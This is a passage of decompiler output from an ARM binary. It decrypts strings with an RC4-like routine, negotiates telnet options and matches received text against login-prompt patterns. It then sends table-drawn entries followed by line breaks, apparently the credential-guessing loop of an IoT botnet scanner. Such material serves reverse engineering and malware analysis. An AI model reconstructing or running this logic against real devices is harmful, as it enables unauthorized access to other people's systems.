                          {
                            *(undefined1 *)(iVar33 + 0x21) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x1000000000000) != (undefined1  [16])0x0
                             ) {
                            *(undefined1 *)(iVar33 + 0x22) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x100000000000000) !=
                              (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x23) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x1) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x24) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x100) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x25) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x10000) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x26) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x1000000) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x27) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x28) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x10000000000) != (undefined1  [16])0x0)
                          {
                            *(undefined1 *)(iVar33 + 0x29) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x1000000000000) != (undefined1  [16])0x0
                             ) {
                            *(undefined1 *)(iVar33 + 0x2a) = 0x41;
                          }
                          if ((auVar96 & (undefined1  [16])0x100000000000000) !=
                              (undefined1  [16])0x0) {
                            *(undefined1 *)(iVar33 + 0x2b) = 0x41;
                          }
                        } while (uVar85 != uVar93);
                        if (uVar52 == uVar85) goto LAB_0004bcec;
                      }
                      iVar33 = uVar52 - uVar85;
                      pcVar67 = (char *)(iVar31 + uVar85 + uVar76);
                      do {
                        if (*pcVar67 == '\0') {
                          *pcVar67 = 'A';
                        }
                        pcVar67 = pcVar67 + 1;
                        iVar33 = iVar33 + -1;
                      } while (iVar33 != 0);
LAB_0004bcec:
                      uVar69 = DAT_00086858;
                      if (uVar52 != 0xffffffff && (int)(uVar52 + 1) < 0 == SCARRY4(uVar52,1)) {
                        uVar52 = *puVar66 + uVar52;
                        *puVar66 = uVar52;
                        *puVar64 = uVar69;
LAB_0004bd84:
                        puVar79 = DAT_000867ec;
                        iVar33 = *piVar77;
                        if (10 < iVar33 - 2U) goto LAB_0005120c;
                        pcVar67 = local_1980;
                        switch(iVar33) {
                        case 2:
                          if (*(char *)((int)DAT_000867ec + 0x18e) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x62];
                            uVar76 = (uint)*(ushort *)(puVar79 + 99);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar76 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar52 = 1;
                              do {
                                uVar93 = (uVar52 >> 0x1f | uVar52 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                puVar82 = (uint *)(uint)*pbVar92;
                                if (-1 < (int)uVar52) {
                                  uVar93 = uVar52 >> 0x1f | uVar52 << 1;
                                }
                                uVar76 = uVar76 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar52 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar52 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar52 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar52 = uVar93;
                              } while (uVar76 != 0);
                              uVar52 = *puVar66;
                            }
                            *(undefined1 *)((int)puVar79 + 0x18e) = 0;
                          }
                          pbVar92 = (byte *)puVar79[0x62];
                          uVar76 = FUN_000617fc(pbVar92);
                          if (uVar76 <= uVar52) {
                            uVar85 = 0;
                            iVar33 = iVar31;
                            do {
                              uVar93 = 0;
                              if (uVar76 != 0) {
                                while( true ) {
                                  puVar48 = (uint *)(uint)pbVar92[uVar93];
                                  if (puVar48 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(iVar33 + uVar93);
                                  }
                                  if (puVar48 != (uint *)0x3f && puVar82 != puVar48) break;
                                  uVar93 = uVar93 + 1;
                                  if (uVar76 == uVar93) goto LAB_0004ea74;
                                }
                              }
                              if (uVar93 == uVar76) {
LAB_0004ea74:
                                iVar33 = uVar85 + uVar76;
                                goto LAB_0004ea78;
                              }
                              uVar85 = uVar85 + 1;
                              iVar33 = iVar33 + 1;
                            } while (uVar85 <= uVar52 - uVar76);
                          }
                          iVar33 = -1;
LAB_0004ea78:
                          FUN_00039a00(local_1980);
                          uVar52 = (uint)*(ushort *)(puVar79 + 99);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar52 != 0) {
                            iVar34 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar76 = 1;
                            do {
                              iVar34 = (iVar34 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar34);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar34 + (ushort)bVar51;
                              iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar35);
                              *(undefined1 *)((int)local_278 + iVar34) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar76) {
                                uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                              }
                              uVar52 = uVar52 - 1;
                              uVar93 = *(byte *)((int)local_278 +
                                                ((uint)*(byte *)((int)local_278 +
                                                                (uint)(byte)(cVar70 + bVar51)) +
                                                 (uint)*(byte *)((int)local_278 + iVar35) & 0xff)) ^
                                       uVar85;
                              uVar76 = uVar93 & 0xff;
                              *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                         ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                              pbVar92 = pbVar92 + 1;
                              uVar76 = uVar85;
                            } while (uVar52 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 0x18e) = 1;
                          if (iVar33 == -1) {
                            uVar52 = *puVar66;
                            if (0 < (int)uVar52) {
                              puVar82 = (uint *)0x0;
                              pcVar67 = pcVar65;
                              do {
                                while( true ) {
                                  if (*pcVar67 != -1) goto LAB_0004ece0;
                                  pcVar75 = pcVar65 + uVar52;
                                  pcVar50 = pcVar67 + 1;
                                  if (pcVar75 <= pcVar50) goto LAB_0004ece0;
                                  cVar70 = *pcVar50;
                                  if (cVar70 != -3) break;
                                  if ((pcVar67 + 2 < pcVar75) && (pcVar67[2] == '\x1f')) {
                                    local_1980[0] = (char)uVar18;
                                    local_1980[1] = (char)((ulonglong)uVar18 >> 8);
                                    auStack_197e = SUB82((ulonglong)uVar18 >> 0x10,0);
                                    piStack_197c = (int *)((ulonglong)uVar18 >> 0x20);
                                    local_278[0] = CONCAT53(local_278[0]._3_5_,0x1f0000);
                                    local_278[0] = CONCAT62(local_278[0]._2_6_,0xfbff);
                                    cStack_1978 = -0x10;
                                    FUN_0005d2e8(*puVar74,local_278,3);
                                    uVar52 = *puVar74;
                                    uVar69 = 9;
                                    pcVar50 = local_1980;
                                  }
                                  else {
LAB_0004ec6c:
                                    pcVar68 = pcVar67 + 2;
                                    if (pcVar75 <= pcVar68) goto LAB_0004ece0;
                                    if (cVar70 == -5) {
                                      cVar70 = -3;
LAB_0004ec94:
                                      *pcVar50 = cVar70;
                                    }
                                    else if (cVar70 == -3) {
                                      cVar70 = -4;
                                      goto LAB_0004ec94;
                                    }
                                    if (*pcVar68 == -5) {
                                      cVar70 = -3;
LAB_0004ecb8:
                                      *pcVar68 = cVar70;
                                    }
                                    else if (*pcVar68 == -3) {
                                      cVar70 = -4;
                                      goto LAB_0004ecb8;
                                    }
                                    uVar52 = *puVar74;
                                    uVar69 = 3;
                                    pcVar50 = pcVar67;
                                  }
                                  FUN_0005d2e8(uVar52,pcVar50,uVar69);
                                  puVar82 = (uint *)((int)puVar82 + 3);
                                  pcVar67 = pcVar67 + 3;
                                  uVar52 = *puVar66;
                                  if ((int)uVar52 <= (int)puVar82) goto LAB_0004ece0;
                                }
                                if (cVar70 != -1) goto LAB_0004ec6c;
                                puVar82 = (uint *)((int)puVar82 + 2);
                                pcVar67 = pcVar67 + 2;
                                uVar52 = *puVar66;
                              } while ((int)puVar82 < (int)uVar52);
LAB_0004ece0:
                              puVar48 = puVar82;
                              if ((int)puVar82 < 1) goto LAB_0004bd4c;
                              *piVar77 = 3;
                              break;
                            }
                            goto LAB_00051200;
                          }
                          FUN_0005d2e8(*puVar74,&DAT_00014ea3,0x12);
                          iVar33 = 0xc;
                          *piVar77 = 0xc;
                          goto LAB_0005120c;
                        case 3:
                          if (*(char *)((int)DAT_000867ec + 0x166) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x58];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x59);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              bVar51 = 0;
                              cVar70 = '\0';
                              uVar76 = 1;
                              do {
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                cVar3 = *(char *)((int)local_278 + iVar33);
                                bVar51 = cVar3 + bVar51;
                                sVar1 = (short)iVar33 + (ushort)bVar51;
                                iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar4 = *(char *)((int)local_278 + iVar34);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uint)bVar51);
                                cVar70 = cVar4 + cVar70;
                                *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (uint)(byte)(cVar70 + bVar51)) +
                                                   (uint)*(byte *)((int)local_278 + iVar34) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                pcVar67 = (char *)((uint)*pbVar92 ^ uVar76 >> 4 ^
                                                  (uVar93 << 3 | uVar76 >> 5));
                                *pbVar92 = (byte)pcVar67;
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x166) = 0;
                          }
                          uVar97 = FUN_00051c38(puVar79[0x58],&DAT_00014dfa);
                          puVar79 = DAT_000867ec;
                          puVar82 = (uint *)((ulonglong)uVar97 >> 0x20);
                          piVar45 = (int *)uVar97;
                          if (*(char *)((int)DAT_000867ec + 0x166) == '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x58];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x59);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            puVar82 = extraout_r1_03;
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              puVar82 = (uint *)0x0;
                              iVar34 = 0;
                              uVar76 = 1;
                              do {
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                puVar82 = (uint *)((uint)bVar51 + (int)puVar82);
                                sVar1 = (short)iVar33 + ((ushort)puVar82 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + ((uint)puVar82 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + ((uint)puVar82 & 0xff)) = bVar51;
                                uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar76) {
                                  uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar93 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + (int)puVar82 & 0xffU)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar85;
                                uVar76 = uVar93 & 0xff;
                                pcVar67 = (char *)((uint)*pbVar92 ^ uVar76 >> 4 ^
                                                  (uVar93 << 3 | uVar76 >> 5));
                                *pbVar92 = (byte)pcVar67;
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar85;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x166) = 1;
                          }
                          puVar78 = (uint *)*puVar66;
                          puVar48 = puVar78;
LAB_0004c980:
                          do {
                            puVar42 = puVar48;
                            if ((int)puVar42 < 2) {
                              if (piVar45 == (int *)0x0) goto LAB_00051200;
                              iVar33 = piVar45[1];
                              if (iVar33 < 1) {
                                puVar82 = (uint *)0x0;
                              }
                              else {
                                iVar35 = *piVar45;
                                iVar34 = 0;
                                do {
                                  iVar36 = *(int *)(iVar35 + iVar34 * 4);
                                  puVar82 = (uint *)FUN_000617fc(iVar36);
                                  if (puVar82 <= puVar78) {
                                    uVar52 = 0;
                                    iVar37 = iVar31;
                                    do {
                                      puVar48 = (uint *)0x0;
                                      if (puVar82 != (uint *)0x0) {
                                        while( true ) {
                                          pcVar50 = (char *)(uint)*(byte *)(iVar36 + (int)puVar48);
                                          if (pcVar50 != (char *)0x3f) {
                                            pcVar67 = (char *)(uint)*(byte *)(iVar37 + (int)puVar48)
                                            ;
                                          }
                                          if (pcVar50 != (char *)0x3f && pcVar67 != pcVar50) break;
                                          puVar48 = (uint *)((int)puVar48 + 1);
                                          if (puVar82 == puVar48) goto LAB_0004f968;
                                        }
                                      }
                                      if (puVar48 == puVar82) {
LAB_0004f968:
                                        puVar82 = (uint *)(uVar52 + (int)puVar82);
                                        if (puVar82 != (uint *)0xffffffff) goto LAB_0004ffd8;
                                        break;
                                      }
                                      uVar52 = uVar52 + 1;
                                      iVar37 = iVar37 + 1;
                                    } while (uVar52 <= (uint)((int)puVar78 - (int)puVar82));
                                  }
                                  iVar34 = iVar34 + 1;
                                } while (iVar34 != iVar33);
                                puVar82 = (uint *)0x0;
LAB_0004ffd8:
                                if (0 < iVar33) {
                                  iVar34 = 0;
                                  do {
                                    if (*(int *)(*piVar45 + iVar34 * 4) != 0) {
                                      thunk_FUN_0005ae1c();
                                      iVar33 = piVar45[1];
                                      *(undefined4 *)(*piVar45 + iVar34 * 4) = 0;
                                    }
                                    iVar34 = iVar34 + 1;
                                  } while (iVar34 < iVar33);
                                }
                              }
                              if (*piVar45 != 0) {
                                thunk_FUN_0005ae1c();
                              }
                              thunk_FUN_0005ae1c(piVar45);
joined_r0x0005005c:
                              puVar48 = puVar82;
                              if ((int)puVar82 < 1) goto LAB_0004bd4c;
                              iVar33 = *piVar60;
                              if (iVar33 != 0) {
LAB_000502a8:
                                uVar52 = *puVar74;
                                puVar79 = (undefined4 *)(iVar33 + (uint)*pbVar62 * 8 + 8);
                                uVar84 = *puVar79;
                                *piVar56 = (int)puVar79;
                                uVar69 = FUN_000617fc(uVar84);
                                FUN_0005d2e8(uVar52,uVar84,uVar69);
                                FUN_0005d2e8(*puVar74,"\r\n",2);
                                *piVar77 = 4;
                                goto LAB_0004bd4c;
                              }
                              iVar33 = thunk_FUN_0005b8cc(0x19c);
                              *piVar60 = iVar33;
                              if (iVar33 != 0) {
                                iVar34 = 0;
                                FUN_00061140(iVar33,0,0x19c);
                                do {
                                  if ((&DAT_000163e8)[iVar34 * 0x19c] == '\0') {
                                    uVar52 = *puVar66;
                                    puVar83 = (&PTR_s_Login_authentication_000163ec)[iVar34 * 0x67];
                                    uVar76 = FUN_000617fc(puVar83);
                                    if (uVar76 <= uVar52) {
                                      uVar93 = uVar52 - uVar76;
                                      uVar85 = 0;
                                      iVar33 = iVar31;
                                      do {
                                        uVar88 = 0;
                                        if (uVar76 != 0) {
                                          while( true ) {
                                            uVar89 = (uint)(byte)puVar83[uVar88];
                                            if (uVar89 != 0x3f) {
                                              uVar52 = (uint)*(byte *)(iVar33 + uVar88);
                                            }
                                            if (uVar89 != 0x3f && uVar52 != uVar89) break;
                                            uVar88 = uVar88 + 1;
                                            if (uVar76 == uVar88) goto LAB_0004cf54;
                                          }
                                        }
                                        if (uVar88 == uVar76) {
LAB_0004cf54:
                                          iVar33 = uVar85 + uVar76;
                                          goto joined_r0x0004d4b0;
                                        }
                                        uVar85 = uVar85 + 1;
                                        iVar33 = iVar33 + 1;
                                      } while (uVar85 <= uVar93);
                                    }
                                  }
                                  else {
                                    pcVar67 = (&PTR_s_Login_authentication_000163ec)[iVar34 * 0x67];
                                    cVar70 = *pcVar67;
                                    if (cVar70 == '\0') {
                                      uVar52 = 0;
                                    }
                                    else {
                                      iVar33 = 0;
                                      iVar35 = 1;
                                      pcVar50 = pcVar67;
                                      uVar76 = 1;
                                      uVar85 = 0;
                                      do {
                                        uVar52 = uVar76;
                                        switch(cVar70) {
                                        case '$':
                                          uVar23 = 3;
                                          goto LAB_0004d244;
                                        default:
                                          (&DAT_00086430)[uVar85 * 8] = 7;
                                          *(char *)(uVar85 * 8 + 0x86434) = cVar70;
                                          break;
                                        case '*':
                                          (&DAT_00086430)[uVar85 * 8] = 5;
                                          break;
                                        case '+':
                                          (&DAT_00086430)[uVar85 * 8] = 6;
                                          break;
                                        case '.':
                                          uVar23 = 1;
                                          goto LAB_0004d244;
                                        case '?':
                                          uVar23 = 4;
                                          goto LAB_0004d244;
                                        case '[':
                                          if (pcVar67[iVar33 + 1] == '^') {
                                            (&DAT_00086430)[uVar85 * 8] = 9;
                                            iVar33 = iVar33 + 1;
                                            if (pcVar50[2] == '\0') goto LAB_0004cf60;
                                          }
                                          else {
                                            (&DAT_00086430)[uVar85 * 8] = 8;
                                          }
                                          cVar70 = pcVar67[iVar33 + 1];
                                          iVar36 = iVar35;
                                          iVar37 = iVar33 + 1;
                                          if (cVar70 == '\\') goto LAB_0004d2c8;
                                          while (iVar33 = iVar37, cVar70 != '\0' && cVar70 != ']') {
                                            if (0x27 < iVar36) goto LAB_0004cf60;
                                            while( true ) {
                                              (&DAT_00086930)[iVar36] = cVar70;
                                              iVar36 = iVar36 + 1;
                                              cVar70 = pcVar67[iVar33 + 1];
                                              iVar37 = iVar33 + 1;
                                              if (cVar70 != '\\') break;
LAB_0004d2c8:
                                              if ((0x26 < iVar36) ||
                                                 (iVar33 = iVar33 + 2, pcVar67[iVar33] == '\0'))
                                              goto LAB_0004cf60;
                                              (&DAT_00086930)[iVar36] = 0x5c;
                                              iVar36 = iVar36 + 1;
                                              cVar70 = pcVar67[iVar33];
                                            }
                                          }
                                          if (0x27 < iVar36) goto LAB_0004cf60;
                                          (&DAT_00086930)[iVar36] = 0;
                                          *(undefined **)(uVar85 * 8 + 0x86434) =
                                               &DAT_00086930 + iVar35;
                                          iVar35 = iVar36 + 1;
                                          break;
                                        case '\\':
                                          iVar36 = iVar33 + 1;
                                          switch(pcVar67[iVar36]) {
                                          case 'D':
                                            (&DAT_00086430)[uVar85 * 8] = 0xb;
                                            iVar33 = iVar36;
                                            break;
                                          case 'E':
                                          case 'F':
                                          case 'G':
                                          case 'H':
                                          case 'I':
                                          case 'J':
                                          case 'K':
                                          case 'L':
                                          case 'M':
                                          case 'N':
                                          case 'O':
                                          case 'P':
                                          case 'Q':
                                          case 'R':
                                          case 'T':
                                          case 'U':
                                          case 'V':
                                          case 'X':
                                          case 'Y':
                                          case 'Z':
                                          case '[':
                                          case '\\':
                                          case ']':
                                          case '^':
                                          case '_':
                                          case '`':
                                          case 'a':
                                          case 'b':
                                          case 'c':
                                          case 'e':
                                          case 'f':
                                          case 'g':
                                          case 'h':
                                          case 'i':
                                          case 'j':
                                          case 'k':
                                          case 'l':
                                          case 'm':
                                          case 'n':
                                          case 'o':
                                          case 'p':
                                          case 'q':
                                          case 'r':
                                          case 't':
                                          case 'u':
                                          case 'v':
switchD_0004d13c_caseD_45:
                                            (&DAT_00086430)[uVar85 * 8] = 7;
                                            *(char *)(uVar85 * 8 + 0x86434) = pcVar67[iVar36];
                                            iVar33 = iVar36;
                                            break;
                                          case 'S':
                                            (&DAT_00086430)[uVar85 * 8] = 0xf;
                                            iVar33 = iVar36;
                                            break;
                                          case 'W':
                                            (&DAT_00086430)[uVar85 * 8] = 0xd;
                                            iVar33 = iVar36;
                                            break;
                                          case 'd':
                                            (&DAT_00086430)[uVar85 * 8] = 10;
                                            iVar33 = iVar36;
                                            break;
                                          case 's':
                                            (&DAT_00086430)[uVar85 * 8] = 0xe;
                                            iVar33 = iVar36;
                                            break;
                                          case 'w':
                                            (&DAT_00086430)[uVar85 * 8] = 0xc;
                                            iVar33 = iVar36;
                                            break;
                                          default:
                                            if (pcVar67[iVar36] != '\0')
                                            goto switchD_0004d13c_caseD_45;
                                          }
                                          break;
                                        case '^':
                                          uVar23 = 2;
LAB_0004d244:
                                          (&DAT_00086430)[uVar85 * 8] = uVar23;
                                        }
                                        if (pcVar67[iVar33] == '\0') goto LAB_0004cf60;
                                        iVar33 = iVar33 + 1;
                                        pcVar50 = pcVar67 + iVar33;
                                        cVar70 = *pcVar50;
                                      } while ((cVar70 != '\0') &&
                                              (uVar76 = uVar52 + 1, uVar85 = uVar52, uVar52 < 0x1d))
                                      ;
                                    }
                                    local_1980[0] = '\0';
                                    local_1980[1] = '\0';
                                    auStack_197e = (undefined1  [2])0x0;
                                    (&DAT_00086430)[uVar52 * 8] = 0;
                                    if (DAT_00086430 == '\x02') {
                                      iVar33 = FUN_00059b38(&DAT_00086438,pcVar65,local_1980);
                                      iVar33 = iVar33 + -1;
joined_r0x0004d4b0:
                                      if (iVar33 != -1) {
                                        FUN_00036ed0(*piVar60,&DAT_000163e8 + iVar34 * 0x19c,0x19c);
                                        iVar33 = *piVar60;
                                        uVar76 = (uint)*(byte *)(iVar33 + 0x198);
                                        uVar52 = 0x28;
                                        if (uVar76 < 0x28) {
                                          uVar52 = uVar76;
                                        }
                                        if (uVar76 < uVar52 + 10) {
                                          local_198c = (uint *)DAT_00086878;
                                          uVar85 = DAT_00086874;
                                          uVar93 = DAT_00086868;
                                          uVar88 = DAT_00086880;
                                          uVar89 = DAT_0008686c;
                                          uVar72 = DAT_00086870;
                                          uVar73 = DAT_00086884;
                                          piVar45 = DAT_0008687c;
                                          do {
                                            uVar91 = uVar72 ^ uVar88;
                                            uVar80 = uVar85 ^ uVar73;
                                            uVar90 = uVar80 ^ uVar89;
                                            uVar94 = uVar91 << 0xd | uVar80 >> 0x13;
                                            uVar80 = uVar80 << 0xd | uVar91 >> 0x13;
                                            uVar91 = uVar91 ^ uVar93;
                                            iVar34 = uVar94 + uVar90 + (uint)CARRY4(uVar80,uVar91);
                                            lVar6 = (ulonglong)(uVar88 + uVar93) * 0xaaaaaaab;
                                            uVar88 = (uVar73 + uVar89 + (uint)CARRY4(uVar88,uVar93))
                                                     * -0x55555555 +
                                                     (uVar88 + uVar93) * -0x55555556 +
                                                     (int)((ulonglong)lVar6 >> 0x20);
                                            if (uVar88 < 0x55555556 &&
                                                (uint)(0x55555555 < (uint)lVar6) <=
                                                uVar88 + 0xaaaaaaab) {
                                              FUN_00037430(uVar80 + uVar91,iVar34,0x2cf0,0);
                                              uVar44 = extraout_r2_00 & 0x3ff8;
                                              puVar79 = (undefined4 *)&DAT_00023384;
                                            }
                                            else {
                                              FUN_00037430(uVar80 + uVar91,iVar34,0x4e0,0);
                                              uVar44 = extraout_r2 & 0x7f8;
                                              puVar79 = &DAT_00015f08;
                                            }
                                            uVar87 = (uint)piVar45 ^ uVar89 ^ uVar85;
                                            uVar43 = (uint)local_198c ^ uVar93 ^ uVar72;
                                            uVar85 = (uint)piVar45 ^ uVar89 ^
                                                     (uVar85 << 0x11 | uVar72 >> 0xf) ^ uVar90;
                                            piVar45 = (int *)(uVar85 ^ (uVar87 << 0x11 |
                                                                       uVar43 >> 0xf));
                                            uVar94 = uVar87 ^ uVar94;
                                            uVar89 = uVar94 ^ uVar90;
                                            uVar80 = uVar43 ^ uVar80;
                                            uVar88 = uVar94 << 0xd | uVar80 >> 0x13;
                                            uVar73 = uVar80 << 0xd | uVar94 >> 0x13;
                                            uVar72 = (uint)local_198c ^ uVar93 ^ uVar72 << 0x11 ^
                                                     uVar91;
                                            uVar93 = uVar80 ^ uVar91;
                                            local_198c = (uint *)(uVar72 ^ uVar43 << 0x11);
                                            uVar72 = uVar72 ^ uVar43;
                                            uVar85 = uVar85 ^ uVar87;
                                            iVar34 = iVar33 + uVar76 * 8;
                                            uVar69 = ((undefined4 *)((int)puVar79 + uVar44))[1];
                                            uVar76 = uVar76 + 1;
                                            *(undefined4 *)(iVar34 + 8) =
                                                 *(undefined4 *)((int)puVar79 + uVar44);
                                            *(undefined4 *)(iVar34 + 0xc) = uVar69;
                                          } while ((uVar52 + 10 & 0xff) != uVar76);
                                          *(char *)(iVar33 + 0x198) = (char)uVar76;
                                          DAT_00086868 = uVar93;
                                          DAT_0008686c = uVar89;
                                          DAT_00086870 = uVar72;
                                          DAT_00086874 = uVar85;
                                          DAT_00086878 = (uint)local_198c;
                                          DAT_0008687c = piVar45;
                                          DAT_00086880 = uVar88;
                                          DAT_00086884 = uVar73;
                                        }
                                        if (100 < (uVar76 & 0xff)) {
                                          *(undefined1 *)(iVar33 + 0x198) = 100;
                                        }
                                        goto LAB_000502a8;
                                      }
                                    }
                                    else {
                                      iVar33 = 0;
                                      do {
                                        pcVar67 = (char *)(iVar31 + iVar33);
                                        iVar35 = FUN_00059b38(&DAT_00086430,pcVar67,local_1980);
                                        if (iVar35 != 0) {
                                          if (*pcVar67 != '\0') goto joined_r0x0004d4b0;
                                          break;
                                        }
                                        iVar33 = iVar33 + 1;
                                      } while (*pcVar67 != '\0');
                                    }
                                  }
LAB_0004cf60:
                                  iVar34 = iVar34 + 1;
                                } while (iVar34 != 0x81);
                                iVar34 = 0;
                                FUN_00061140(*piVar60,0,0x19c);
                                iVar33 = *piVar60;
                                *(undefined4 *)(iVar33 + 8) = uVar19;
                                *(undefined4 *)(iVar33 + 0xc) = uVar20;
                                *(undefined1 *)(iVar33 + 0x198) = 0;
                                *(undefined4 *)(iVar33 + 4) = 0;
                                uVar52 = DAT_00086868;
                                iVar33 = *piVar60;
                                *(undefined4 *)(iVar33 + 0x10) = uVar21;
                                *(undefined **)(iVar33 + 0x14) = puVar22;
                                local_19a4 = DAT_00086878;
                                iVar33 = *piVar60;
                                local_198c = (uint *)DAT_0008687c;
                                uVar76 = DAT_00086874;
                                uVar85 = DAT_00086870;
                                uVar93 = DAT_0008686c;
                                uVar88 = DAT_00086880;
                                uVar89 = DAT_00086884;
                                do {
                                  uVar72 = uVar76 ^ uVar89;
                                  uVar73 = uVar85 ^ uVar88;
                                  uVar80 = uVar72 ^ uVar93;
                                  uVar91 = uVar73 << 0xd | uVar72 >> 0x13;
                                  uVar72 = uVar72 << 0xd | uVar73 >> 0x13;
                                  uVar73 = uVar73 ^ uVar52;
                                  iVar35 = uVar91 + uVar80 + (uint)CARRY4(uVar72,uVar73);
                                  lVar6 = (ulonglong)(uVar88 + uVar52) * 0xaaaaaaab;
                                  uVar88 = (uVar89 + uVar93 + (uint)CARRY4(uVar88,uVar52)) *
                                           -0x55555555 +
                                           (uVar88 + uVar52) * -0x55555556 +
                                           (int)((ulonglong)lVar6 >> 0x20);
                                  if (uVar88 < 0x55555556 &&
                                      (uint)(0x55555555 < (uint)lVar6) <= uVar88 + 0xaaaaaaab) {
                                    FUN_00037430(uVar72 + uVar73,iVar35,0x2cf0,0);
                                    uVar90 = extraout_r2_02 & 0x3ff8;
                                    puVar79 = (undefined4 *)&DAT_00023384;
                                  }
                                  else {
                                    FUN_00037430(uVar72 + uVar73,iVar35,0x4e0,0);
                                    uVar90 = extraout_r2_01 & 0x7f8;
                                    puVar79 = &DAT_00015f08;
                                  }
                                  uVar44 = (uint)local_198c ^ uVar93 ^ uVar76;
                                  uVar94 = local_19a4 ^ uVar52 ^ uVar85;
                                  uVar76 = (uint)local_198c ^ uVar93 ^
                                           (uVar76 << 0x11 | uVar85 >> 0xf) ^ uVar80;
                                  local_198c = (uint *)(uVar76 ^ (uVar44 << 0x11 | uVar94 >> 0xf));
                                  uVar91 = uVar44 ^ uVar91;
                                  uVar93 = uVar91 ^ uVar80;
                                  uVar72 = uVar94 ^ uVar72;
                                  uVar89 = uVar72 << 0xd | uVar91 >> 0x13;
